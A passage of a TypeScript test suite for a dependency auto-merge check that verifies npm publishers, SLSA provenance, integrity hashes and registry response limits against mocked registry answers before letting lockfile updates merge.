      /the registry answered 502 to GET /,
    ],
    [
      'a 429',
      () => registryAnswers.set(TINYPS_PACKUMENT, { status: 429, raw: 'Too Many Requests' }),
      'retry',
      /the registry answered 429 to GET /,
    ],
    [
      'another status',
      () => registryAnswers.set(TINYPS_PACKUMENT, { status: 403, raw: 'Forbidden' }),
      'ask',
      /the registry answered 403 to GET /,
    ],
    [
      'a 404 for the attestations its packument marks',
      () => registryAnswers.delete(TINYPS_ATTESTATIONS),
      'ask',
      /the registry answered 404 to GET http:\/\/127\.0\.0\.1:\d+\/-\/npm\/v1\/attestations\/tinyps@0\.5\.1, whose entry marks attestations/,
    ],
    [
      'an answer that is no UTF-8',
      () => registryAnswers.set(TINYPS_PACKUMENT, { status: 200, raw: Buffer.from([0x7b, 0xff]) }),
      'ask',
      /the answer to GET http:\/\/127\.0\.0\.1:\d+\/tinyps is no UTF-8 text/,
    ],
    [
      'an answer that is no JSON',
      () => registryAnswers.set(TINYPS_PACKUMENT, { status: 200, raw: 'not json' }),
      'ask',
      /the text is no JSON/,
    ],
    [
      'an answer over 100 MiB',
      () =>
        registryAnswers.set(TINYPS_PACKUMENT, {
          status: 200,
          raw: Buffer.alloc(100 * 1024 * 1024 + 1, 0x20),
        }),
      'ask',
      /answered more than 104857600 bytes/,
    ],
    [
      'an attestations answer over 1 MiB',
      () =>
        registryAnswers.set(TINYPS_ATTESTATIONS, {
          status: 200,
          raw: Buffer.alloc(1024 * 1024 + 1, 0x20),
        }),
      'ask',
      /attestations\/tinyps@0\.5\.1 answered more than 1048576 bytes/,
    ],
    [
      'a maintainer with an empty name',
      servedPackument(served => (served.maintainers = [{ name: '', email: 'a@example.com' }])),
      'ask',
      /does not match its schema at maintainers\.0\.name/,
    ],
    [
      'a maintainer name of 215 characters',
      servedPackument(
        served => (served.maintainers = [{ name: 'a'.repeat(215), email: 'a@example.com' }]),
      ),
      'ask',
      /does not match its schema at maintainers\.0\.name/,
    ],
    [
      'more than 1000 maintainers',
      servedPackument(
        served =>
          (served.maintainers = Array.from({ length: 1001 }, (_, at) => ({
            name: `owner-${at}`,
            email: 'a@example.com',
          }))),
      ),
      'ask',
      /does not match its schema at maintainers/,
    ],
    [
      'the packument of another name',
      servedPackument(served => (served.name = 'tinyps-fork')),
      'ask',
      /answered the packument of "tinyps-fork"/,
    ],
    [
      'a publish time that is no ISO time',
      servedPackument(served => (served.time['0.5.1'] = 'Tue, 24 Nov 2026 12:00:00 GMT')),
      'ask',
      /the version does not match its schema at "0\.5\.1\.time"/,
    ],
    [
      'a version without its publish time',
      servedPackument(served => delete served.time['0.5.1']),
      'ask',
      /the version does not match its schema at "0\.5\.1\.time"/,
    ],
    [
      'an integrity that is no sha512',
      servedPackument(served => {
        const entry = served.versions['0.5.1'];
        if (entry !== undefined)
          entry.dist.integrity = 'sha1-3e4119d023ff62f8ec30e39f76cfdad5dc3a5d0c';
      }),
      'ask',
      /the version does not match its schema at "0\.5\.1\.entry\.dist\.integrity"/,
    ],
    [
      'a statement of another version',
      servedAttestations(
        attestationsOf(statementOf('tinyps', '0.5.1', TINYPS, 'pkg:npm/tinyps@0.5.0')),
      ),
      'ask',
      /answered a statement whose subject is not pkg:npm\/tinyps@0\.5\.1/,
    ],
    [
      'a statement of another integrity',
      servedAttestations(
        attestationsOf({
          ...statement,
          subject: [{ name: 'pkg:npm/tinyps@0.5.1', digest: { sha512: 'a'.repeat(128) } }],
        }),
      ),
      'ask',
      /answered a statement whose subject is not pkg:npm\/tinyps@0\.5\.1/,
    ],
    [
      'no provenance statement',
      servedAttestations(attestationsOf()),
      'ask',
      /answered 0 SLSA provenance statements/,
    ],
    [
      'two provenance statements',
      servedAttestations(attestationsOf(statement, statement)),
      'ask',
      /answered 2 SLSA provenance statements/,
    ],
    [
      'a source repository outside GitHub',
      servedAttestations(
        attestationsOf(statementOf('tinyps', '0.5.1', 'https://gitlab.com/tinylibs/tinyps')),
      ),
      'ask',
      /does not match its schema at predicate\.buildDefinition\.externalParameters\.workflow\.repository/,
    ],
    [
      'a source repository URL below the repository',
      servedAttestations(attestationsOf(statementOf('tinyps', '0.5.1', `${TINYPS}/tree/main`))),
      'ask',
      /does not match its schema at predicate\.buildDefinition\.externalParameters\.workflow\.repository/,
    ],
    [
      'an envelope of another payload type',
      servedAttestations({ attestations: [envelopeOf(SLSA, statement, 'application/json')] }),
      'ask',
      /does not match its schema at attestations\.0\.bundle\.dsseEnvelope\.payloadType/,
    ],
    [
      'a provenance attestation whose statement names another predicate type',
      servedAttestations(attestationsOf({ ...statement, predicateType: PUBLISH })),
      'ask',
      /does not match its schema at predicateType/,
    ],
  ];
  for (const [name, arrange, kind, reason] of failed) {
    test(`refuses ${name} from the registry, kind ${kind}`, async () => {
      publishAstro();
      arrange();
      await assertRefused(kind, reason);
    });
  }

  test('keeps the first 1000 characters of a failed answer as the cause', async () => {
    publishAstro();
    registryAnswers.set(TINYPS_PACKUMENT, { status: 502, raw: 'x'.repeat(5000) });
    const stderr = await assertRefused('retry', /the registry answered 502 to GET /);
    assert.ok(stderr.includes('x'.repeat(1000)));
    assert.equal(stderr.includes('x'.repeat(1001)), false);
  });

  // A provenance statement that cannot be read, inside an answer that is UTF-8 JSON itself: the
  // reason names the statement, each end of it as the refusal reads.
  const unreadable: [string, Buffer, string][] = [
    ['no UTF-8', Buffer.from([0x7b, 0xff]), ' is no UTF-8 text'],
    ['no JSON', Buffer.from('not json'), ': the text is no JSON'],
    [
      'a JSON its schema refuses, of two subjects',
      Buffer.from(
        JSON.stringify({ ...statement, subject: [...statement.subject, ...statement.subject] }),
      ),
      ': the JSON does not match its schema at subject',
    ],
  ];
  for (const [name, payload, end] of unreadable) {
    test(`refuses a provenance statement that is ${name}, and names the statement`, async () => {
      publishAstro();
      const dsseEnvelope = {
        payloadType: 'application/vnd.in-toto+json',
        payload: payload.toString('base64'),
      };
      registryAnswers.set(TINYPS_ATTESTATIONS, {
        status: 200,
        body: { attestations: [{ predicateType: SLSA, bundle: { dsseEnvelope } }] },
      });
      const stderr = await assertRefused('ask', /provenance statement/);
      const found = readRefusal(stderr.split('\n').slice(1, -2).join('\n'));
      assert.equal(
        found?.reason,
        `the provenance statement in the answer to GET ${registryUrl}/-/npm/v1/attestations/tinyps@0.5.1${end}`,
      );
    });
  }

  test('reads an attestations answer of exactly 1 MiB', async () => {
    publishAstro();
    const padded = Buffer.alloc(1024 * 1024, 0x20);
    padded.write(JSON.stringify(attestationsOf(statementOf('tinyps', '0.5.1', TINYPS))));
    registryAnswers.set(TINYPS_ATTESTATIONS, { status: 200, raw: padded });
    await assertMergesLine(TINYPS_LINE);
  });

  test('reads a packument of exactly 100 MiB', async () => {
    publishAstro(null);
    const padded = Buffer.alloc(100 * 1024 * 1024, 0x20);
    padded.write(JSON.stringify(packumentOf('tinyps', ['tinylibs-a'], { '0.5.1': [18.1, null] })));
    registryAnswers.set(TINYPS_PACKUMENT, { status: 200, raw: padded });
    await assertMergesLine(TINYPS_LINE);
  });

  // hub 1.0.0 → 1.0.1 starts to depend on `count` names new to the lockfile, each of hub's
  // maintainer and source, so the check reads `count` + 1 versions, each with provenance.
  const hub = (count: number) => {
    const names = Array.from({ length: count }, (_, at) => `dep-${at}`);
    lockOnly(
      snapped(['hub@1.0.0'], { 'hub@1.0.0': {} }),
      snapped(['hub@1.0.1', ...names.map(name => `${name}@1.0.0`)], {
        'hub@1.0.1': Object.fromEntries(names.map(name => [name, '1.0.0'])),
        ...Object.fromEntries(names.map(name => [`${name}@1.0.0`, {}])),
      }),
    );
    const HUB = 'https://github.com/hub-owner/hub';
    publish('hub', ['hub-owner'], { '1.0.0': [30, null], '1.0.1': [3, HUB] });
    for (const name of names) publish(name, ['hub-owner'], { '1.0.0': [3, HUB] });
  };

  test('reads 50 versions, 50 packuments and 50 attestations', async () => {
    hub(49);
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=true\n');
    assert.equal(registryRequests.length, 100);
  });

  test('refuses 51 versions to read before the first request', async () => {
    hub(50);
    await assertRefused('ask', /the pull request adds more new names than the check reads/);
    assert.deepEqual(registryRequests, []);
  });
});

describe('check, the publisher of a held package', () => {
  // postcss 8.5.6 → 8.5.34 beside a held 8.4.31: the version manifest of 8.5.34 is read, then
  // those of 8.5.6 and 8.4.31, nearest first, until one has the same publisher.
  const POSTCSS_BEFORE = lockDocument(['postcss@8.4.31', 'postcss@8.5.6']);
  const POSTCSS_AFTER = lockDocument(['postcss@8.4.31', 'postcss@8.5.34']);
  // An account, `postcss-release`, publishes in the cases that do not judge trusted publishing.
  const RELEASE = 'postcss-release';
  const POSTCSS_LINE = 'each update is a minor or patch version: "postcss" 8.5.6 → 8.5.34 (patch)';
  const NEW = 'GET /postcss/8.5.34';
  const NEAREST = 'GET /postcss/8.5.6';
  const FARTHER = 'GET /postcss/8.4.31';
  // The `_npmUser` of an account, and of trusted publishing, which the registry names
  // `GitHub Actions` beside the provider and the configuration's id.
  const account = (name: string) => ({ name, email: `${name}@example.com` });
  const trusted = (trustedPublisher: Record<string, string>) => ({
    name: 'GitHub Actions',
    email: 'npm-oidc-no-reply@github.com',
    trustedPublisher,
  });
  // A version manifest of postcss with the integrity the lockfile records for it, or the one of
  // `seed`, and the attestations marker when `isAttested`.
  const versionManifest = (
    key: string,
    user: Record<string, unknown> | string,
    seed?: string,
    isAttested = false,
  ) => {
    const [, version = ''] = key.split('/').slice(1);
    const npmUser = typeof user === 'string' ? account(user) : user;
    const attestations = isAttested ? { attestations: { url: 'https://example.com' } } : {};
    const dist = { ...packageOf(`postcss@${version}`, seed).resolution, ...attestations };
    registryAnswers.set(key, {
      status: 200,
      body: { name: 'postcss', version, _npmUser: npmUser, dist },
    });
  };
  // Why a version waits, by the publisher it names, younger than 14 days.
  const NO_MATCH =
    '"postcss@8.5.34" in "pnpm-lock.yaml" is from a publisher of none of the held versions as the lockfile holds them';
  const NONE = '"postcss@8.5.34" in "pnpm-lock.yaml" names no publisher the check can read';
  // The check, asserted to leave the pull request to the person for `start`, about a version
  // public for `days` days.
  const assertYoung = async (start: string, days: number) => {
    answers.set(COMMITS, { status: 200, body: [commit()] });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=false\n');
    assert.equal(
      result.stdout,
      `no merge, left to the person: ${start}, public for ${days} days; it merges from 14 days on, with a later pull request\n`,
    );
  };
  const keys = () => registryRequests.map(({ key }) => key);

  test('merges a version whose publisher published a held version, read nearest first', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    versionManifest(NEAREST, 'postcss-owner');
    versionManifest(FARTHER, RELEASE);
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER]);
  });

  test('reads on past the held version of the same publisher while none has provenance', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    versionManifest(NEAREST, RELEASE);
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER]);
  });

  test('merges a version of a new publisher 14 days public, read from its packument', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    publish('postcss', ['postcss-owner'], { '8.5.34': [20, null, RELEASE] });
    await assertMergesLine(POSTCSS_LINE);
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER, 'GET /postcss']);
  });

  test('leaves a version of a new publisher younger than 14 days to the person', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    publish('postcss', ['postcss-owner'], { '8.5.34': [13.4, null, RELEASE] });
    await assertYoung(NO_MATCH, 13);
  });

  test('reads on past a held version the registry serves with another integrity than the lockfile records', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    versionManifest(NEAREST, RELEASE, 'republished');
    versionManifest(FARTHER, RELEASE);
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER]);
  });

  test('reads the packument of a version the registry serves with another integrity than the lockfile records', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE, 'republished');
    versionManifest(NEAREST, RELEASE);
    publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
    await assertYoung(NONE, 5);
    assert.deepEqual(keys(), [NEW, 'GET /postcss']);
  });

  const attestationsKey = (key: string) =>
    `GET /-/npm/v1/attestations/postcss@${key.split('/').at(-1) ?? ''}`;

  test('merges a version with provenance of the source repository of its nearest held version with it', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE, undefined, true);
    statement(NEW, 'postcss/postcss');
    versionManifest(NEAREST, RELEASE, undefined, true);
    statement(NEAREST, 'postcss/postcss');
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, attestationsKey(NEW), attestationsKey(NEAREST)]);
  });

  test('merges a version with provenance where its held versions have none, every one read', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE, undefined, true);
    versionManifest(NEAREST, RELEASE);
    versionManifest(FARTHER, RELEASE);
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER]);
  });

  // A version with provenance beside a held version with it, each read as a marked version's
  // attestations are: an answer that names no one source repository is the person's.
  const unreadable: [string, () => void, RegExp][] = [
    [
      "a 404 for the held version's attestations",
      () => statement(NEW, 'postcss/postcss'),
      /the registry answered 404 to GET http:\/\/127\.0\.0\.1:\d+\/-\/npm\/v1\/attestations\/postcss@8\.5\.6, whose entry marks attestations/,
    ],
    [
      "a 404 for the version's attestations",
      () => statement(NEAREST, 'postcss/postcss'),
      /attestations\/postcss@8\.5\.34, whose entry marks attestations/,
    ],
    [
      "no provenance statement in the held version's attestations",
      () => {
        statement(NEW, 'postcss/postcss');
        registryAnswers.set(attestationsKey(NEAREST), { status: 200, body: attestationsOf() });
      },
      /answered 0 SLSA provenance statements/,
    ],
    [
      "two provenance statements in the held version's attestations",
      () => {
        statement(NEW, 'postcss/postcss');
        const two = [1, 2].map(() =>
          statementOf('postcss', '8.5.6', 'https://github.com/postcss/postcss'),
        );
        registryAnswers.set(attestationsKey(NEAREST), {
          status: 200,
          body: attestationsOf(...two),
        });
      },
      /answered 2 SLSA provenance statements/,
    ],
  ];
  for (const [name, arrange, reason] of unreadable)
    test(`refuses ${name}, kind ask`, async () => {
      lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
      versionManifest(NEW, RELEASE, undefined, true);
      versionManifest(NEAREST, RELEASE, undefined, true);
      arrange();
      await assertRefused('ask', reason);
    });

  // The attestations of a version of postcss: one SLSA statement naming `repository`.
  const statement = (key: string, repository: string) => {
    const version = key.split('/').at(-1) ?? '';
    registryAnswers.set(`GET /-/npm/v1/attestations/postcss@${version}`, {
      status: 200,
      body: attestationsOf(statementOf('postcss', version, `https://github.com/${repository}`)),
    });
  };
  // Trusted publishing by GitHub, its configuration UUID; read when a test runs.
  const trustedGithub = () => trusted({ id: 'github', oidcConfigId: UUID });

  // A version without provenance from the account of a held version without it, beside a nearer
  // held version with provenance from trusted publishing.
  test('leaves a version without provenance beside a held version with it to the person, whatever its publisher', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    versionManifest(NEAREST, trustedGithub(), undefined, true);
    versionManifest(FARTHER, RELEASE);
    publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
    await assertYoung(
      '"postcss@8.5.34" in "pnpm-lock.yaml" has no provenance where its held version 8.5.6 has it',
      5,
    );
  });

  // One publisher: a version without provenance whose nearest held version has none either, beside
  // a held version above it with provenance.
  test('leaves a version without provenance beside a held version above it with provenance to the person', async () => {
    lockOnly(
      lockDocument(['postcss@8.5.6', 'postcss@9.0.0']),
      lockDocument(['postcss@8.5.7', 'postcss@9.0.0']),
    );
    versionManifest('GET /postcss/8.5.7', RELEASE);
    versionManifest('GET /postcss/8.5.6', RELEASE);
    versionManifest('GET /postcss/9.0.0', RELEASE, undefined, true);
    publish('postcss', ['postcss-owner'], { '8.5.7': [5, null, RELEASE] });
    await assertYoung(
      '"postcss@8.5.7" in "pnpm-lock.yaml" has no provenance where its held version 9.0.0 has it',
      5,
    );
  });

  // The account of a held version without provenance publishes a version with provenance from
  // another repository than that of a nearer held version from trusted publishing.
  test('leaves a version with provenance from another repository than its nearest held version with it to the person', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE, undefined, true);
    statement(NEW, 'attacker/postcss');
    versionManifest(NEAREST, trustedGithub(), undefined, true);
    statement(NEAREST, 'postcss/postcss');
    versionManifest(FARTHER, RELEASE);
    publish('postcss', ['postcss-owner'], {
      '8.5.34': [5, 'https://github.com/attacker/postcss', RELEASE],
    });
    await assertYoung(
      '"postcss@8.5.34" in "pnpm-lock.yaml" is from another source repository, attacker/postcss, than its held version 8.5.6',
      5,
    );
  });

  // Two held versions with provenance of two repositories: the nearer one, though of another
  // publisher, decides; the farther one, of the version's publisher, does not.
  test('compares a version with the nearer of two held versions with provenance of two repositories', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE, undefined, true);
    statement(NEW, 'attacker/postcss');
    versionManifest(NEAREST, trustedGithub(), undefined, true);
    statement(NEAREST, 'postcss/postcss');
    versionManifest(FARTHER, RELEASE, undefined, true);
    statement(FARTHER, 'attacker/postcss');
    publish('postcss', ['postcss-owner'], {
      '8.5.34': [5, 'https://github.com/attacker/postcss', RELEASE],
    });
    await assertYoung(
      '"postcss@8.5.34" in "pnpm-lock.yaml" is from another source repository, attacker/postcss, than its held version 8.5.6',
      5,
    );
    assert.deepEqual(keys(), [
      NEW,
      NEAREST,
      FARTHER,
      attestationsKey(NEW),
      attestationsKey(NEAREST),
      'GET /postcss',
    ]);
  });

  // A `dist` whose attestations marker is no object is none: no integrity, so no publisher.
  const malformed = (key: string, version: string) =>
    registryAnswers.set(key, {
      status: 200,
      body: {
        name: 'postcss',
        version,
        _npmUser: account(RELEASE),
        dist: { ...packageOf(`postcss@${version}`).resolution, attestations: null },
      },
    });

  test('leaves a version whose attestations marker is no object to the person', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    malformed(NEW, '8.5.34');
    publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
    await assertYoung(NONE, 5);
    assert.deepEqual(keys(), [NEW, 'GET /postcss']);
  });

  test('matches no held version whose attestations marker is no object', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    malformed(NEAREST, '8.5.6');
    publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
    await assertYoung(NO_MATCH, 5);
  });

  test('reads the packument of a version without provenance where its nearest held version has it', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, RELEASE);
    versionManifest(NEAREST, RELEASE, undefined, true);
    versionManifest(FARTHER, RELEASE);
    publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
    await assertYoung(
      '"postcss@8.5.34" in "pnpm-lock.yaml" has no provenance where its held version 8.5.6 has it',
      5,
    );
    assert.deepEqual(keys(), [NEW, NEAREST, 'GET /postcss']);
  });

  // A version manifest whose `dist` names no integrity the supply check allows names none.
  const dists: [string, unknown][] = [
    ['an integrity of another algorithm', { integrity: `sha1-${'A'.repeat(27)}=` }],
    ['no integrity', undefined],
  ];
  for (const [name, dist] of dists) {
    test(`reads the packument of a version whose version manifest names ${name}`, async () => {
      lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
      registryAnswers.set(NEW, {
        status: 200,
        body: { name: 'postcss', version: '8.5.34', _npmUser: account(RELEASE), dist },
      });
      versionManifest(NEAREST, RELEASE);
      publish('postcss', ['postcss-owner'], { '8.5.34': [5, null, RELEASE] });
      await assertYoung(NONE, 5);
      assert.deepEqual(keys(), [NEW, 'GET /postcss']);
    });
  }

  test('counts a version the registry serves no version manifest of as one of a new publisher', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    registryAnswers.set(NEW, { status: 404, body: { error: 'Not found' } });
    publish('postcss', ['postcss-owner'], { '8.5.34': [20, null, RELEASE] });
    await assertMergesLine(POSTCSS_LINE);
    assert.deepEqual(keys(), [NEW, 'GET /postcss']);
  });

  // Trusted publishing is judged by its configuration: the registry serves its id as a lower-case
  // UUID, with or without `oidc:`, both read as the same configuration; any other form, or a
  // trusted publisher without both fields, names no publisher.
  const UUID = '73588299-b066-4d29-8676-e890b6f92292';
  const OTHER = '96ef0a26-e627-4d6a-b853-4c052a177a37';
  test('merges a version of the configuration a held version was published from, in either form', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    versionManifest(NEW, trusted({ id: 'github', oidcConfigId: UUID }));
    versionManifest(NEAREST, trusted({ id: 'github', oidcConfigId: `oidc:${UUID}` }));
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
    assert.deepEqual(keys(), [NEW, NEAREST, FARTHER]);
  });

  const others: [string, () => void, string][] = [
    [
      'another configuration than every held version',
      () => {
        versionManifest(NEW, trusted({ id: 'github', oidcConfigId: UUID }));
        versionManifest(NEAREST, trusted({ id: 'github', oidcConfigId: OTHER }));
        versionManifest(FARTHER, trusted({ id: 'github', oidcConfigId: `oidc:${OTHER}` }));
      },
      NO_MATCH,
    ],
    [
      'trusted publishing after an account',
      () => {
        versionManifest(NEW, trusted({ id: 'github', oidcConfigId: UUID }));
        versionManifest(NEAREST, RELEASE);
        versionManifest(FARTHER, RELEASE);
      },
      NO_MATCH,
    ],
    [
      'an account after trusted publishing',
      () => {
        versionManifest(NEW, RELEASE);
        versionManifest(NEAREST, trusted({ id: 'github', oidcConfigId: UUID }));
        versionManifest(FARTHER, trusted({ id: 'github', oidcConfigId: UUID }));
      },
      NO_MATCH,
    ],
    [
      'an account named GitHub Actions after trusted publishing',
      () => {
        versionManifest(NEW, 'GitHub Actions');
        versionManifest(NEAREST, trusted({ id: 'github', oidcConfigId: UUID }));
        versionManifest(FARTHER, trusted({ id: 'github', oidcConfigId: UUID }));
      },
      NONE,
    ],
    [
      'an account named GitHub Actions on every version, without its trusted publisher',
      () => {
        versionManifest(NEW, 'GitHub Actions');
        versionManifest(NEAREST, 'GitHub Actions');
        versionManifest(FARTHER, 'GitHub Actions');
      },
      NONE,
    ],
    [
      'an account named GitLab CI on every version, without its trusted publisher',
      () => {
        versionManifest(NEW, 'GitLab CI');
        versionManifest(NEAREST, 'GitLab CI');
        versionManifest(FARTHER, 'GitLab CI');
      },
      NONE,
    ],
    [
      'a trusted publisher without its provider',
      () => {
        versionManifest(NEW, trusted({ oidcConfigId: UUID }));
        versionManifest(NEAREST, trusted({ oidcConfigId: UUID }));
      },
      NONE,
    ],
    [
      'a configuration id outside the forms the registry serves',
      () => {
        versionManifest(NEW, trusted({ id: 'github', oidcConfigId: UUID.toUpperCase() }));
        versionManifest(NEAREST, trusted({ id: 'github', oidcConfigId: UUID.toUpperCase() }));
      },
      NONE,
    ],
  ];
  for (const [name, arrange, start] of others) {
    test(`leaves a version of ${name} to the person while younger than 14 days`, async () => {
      lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
      arrange();
      publish('postcss', ['postcss-owner'], { '8.5.34': [5, null] });
      await assertYoung(start, 5);
    });
  }

  // An account name is one npm-user-validate 4.0.0 allows: lower case, the characters
  // encodeURIComponent leaves as they are except ', no leading dot, at most 214 characters.
  const accounts: [string, boolean][] = [
    ['a', true],
    ['az09-_.!~*()', true],
    ['a'.repeat(214), true],
    ['a'.repeat(215), false],
    ['.release', false],
    ["o'neil", false],
    ['Release', false],
    ['re lease', false],
  ];
  for (const [name, isAccount] of accounts) {
    test(`${isAccount ? 'merges' : 'leaves to the person'} a version of the account "${name.length > 20 ? `${name.length} characters` : name}" on every version`, async () => {
      lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
      versionManifest(NEW, name);
      versionManifest(NEAREST, name);
      versionManifest(FARTHER, name);
      publish('postcss', ['postcss-owner'], { '8.5.34': [5, null] });
      if (isAccount) await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
      else await assertYoung(NONE, 5);
    });
  }

  // The check on the pull request, asserted to refuse with the kind, writing no merge line.
  const assertRefused = async (kind: string, reason: RegExp) => {
    answers.set(COMMITS, { status: 200, body: [commit()] });
    const result = await check();
    assert.equal(result.status, 2, result.stdout);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
    assert.match(result.stderr, reason);
  };

  const unread: [string, () => void, RegExp][] = [
    [
      'the version manifest of another version',
      () =>
        registryAnswers.set(NEW, {
          status: 200,
          body: { name: 'postcss', version: '8.5.33', _npmUser: { name: RELEASE } },
        }),
      /answered the version manifest of "postcss@8\.5\.33"/,
    ],
    [
      'a version manifest that is no JSON',
      () => registryAnswers.set(NEW, { status: 200, raw: 'not json' }),
      /the answer to GET http:\/\/127\.0\.0\.1:\d+\/postcss\/8\.5\.34: the text is no JSON/,
    ],
    [
      'a version manifest over 1 MiB',
      () => registryAnswers.set(NEW, { status: 200, raw: Buffer.alloc(1024 * 1024 + 1, 0x20) }),
      /answered more than 1048576 bytes/,
    ],
  ];
  for (const [name, arrange, reason] of unread) {
    test(`refuses ${name} from the registry, kind ask`, async () => {
      lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
      arrange();
      await assertRefused('ask', reason);
    });
  }

  test('reads a version manifest of exactly 1 MiB', async () => {
    lockOnly(POSTCSS_BEFORE, POSTCSS_AFTER);
    const padded = Buffer.alloc(1024 * 1024, 0x20);
    const dist = packageOf('postcss@8.5.34').resolution;
    padded.write(
      JSON.stringify({ name: 'postcss', version: '8.5.34', _npmUser: { name: 'owner' }, dist }),
    );
    registryAnswers.set(NEW, { status: 200, raw: padded });
    await assertMerges('"postcss" 8.5.6 → 8.5.34 (patch)');
  });

  // `count` names move a patch, each beside its held version, so each needs at most two version
  // manifests;
  // `extra` adds one more held version to the first name.
  const many = (count: number, extra: boolean) => {
    const names = Array.from({ length: count }, (_, at) => `dep-${at}`);
    const held = extra ? ['dep-0@0.9.0'] : [];
    lockOnly(
      lockDocument([...held, ...names.map(name => `${name}@1.0.0`)]),
      lockDocument([...held, ...names.map(name => `${name}@1.0.1`)]),
    );
  };

  test('reads 600 version manifests', async () => {
    many(300, false);
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=true\n');
    assert.equal(registryRequests.length, 600);
  });

  test('refuses 601 version manifests to read before the first request', async () => {
    many(300, true);
    await assertRefused(
      'ask',
      /the pull request moves more versions of held packages than the check reads: 601 version manifests to read/,
    );
    assert.deepEqual(registryRequests, []);
  });

  test('refuses a 51st packument for a new publisher, kind ask', async () => {
    const names = Array.from({ length: 51 }, (_, at) => `dep-${at}`);
    lockOnly(
      lockDocument(names.map(name => `${name}@1.0.0`)),
      lockDocument(names.map(name => `${name}@1.0.1`)),
    );
    for (const name of names) {
      registryAnswers.set(`GET /${name}/1.0.1`, {
        status: 200,
        body: {
          name,
          version: '1.0.1',
          _npmUser: { name: RELEASE },
          dist: packageOf(`${name}@1.0.1`).resolution,
        },
      });
      publish(name, ['owner'], { '1.0.1': [20, null, RELEASE] });
    }
    await assertRefused(
      'ask',
      /the pull request needs more packuments than the check reads, at most 50/,
    );
    assert.equal(registryRequests.filter(({ key }) => /^GET \/dep-\d+$/.test(key)).length, 50);
  });

  // hub 1.0.0 → 1.0.1 starts to depend on dep-0, new to the lockfile, of hub's maintainer and
  // source, so the check reads the packuments of both; `parent` and `head` add packages without
  // dependencies to each side.
  const HUB = 'https://github.com/hub-owner/hub';
  const hubWith = (parent: string[], head: string[]) => {
    const alone = (keys: string[]) => Object.fromEntries(keys.map(key => [key, {}]));
    lockOnly(
      snapped(['hub@1.0.0', ...parent], { 'hub@1.0.0': {}, ...alone(parent) }),
      snapped(['hub@1.0.1', 'dep-0@1.0.0', ...head], {
        'hub@1.0.1': { 'dep-0': '1.0.0' },
        'dep-0@1.0.0': {},
        ...alone(head),
      }),
    );
    publish('dep-0', ['hub-owner'], { '1.0.0': [3, HUB] });
  };

  const consumers: [string, string, RegExp][] = [
    [
      'merges',
      PUBLISHER,
      /^merge once the required checks pass: each update is a minor or patch version, or a step named beside it lets it through: "hub" 1\.0\.0 → 1\.0\.1 \(patch\), "dep-0" 1\.0\.0 \(same-maintainers, hub-owner\/hub, under "hub" 1\.0\.0 → 1\.0\.1 \(patch\)\)\n$/,
    ],
    [
      'leaves to the person',
      'someone-else',
      /^no merge, left to the person: "hub@1\.0\.1" in "pnpm-lock\.yaml" is from a publisher of none of the held versions as the lockfile holds them, public for 3 days; it merges from 14 days on, with a later pull request\n$/,
    ],
  ];
  for (const [verdict, publisher, line] of consumers) {
    test(`${verdict} a consumer's version by the publisher its packument names, ${publisher}`, async () => {
      hubWith([], []);
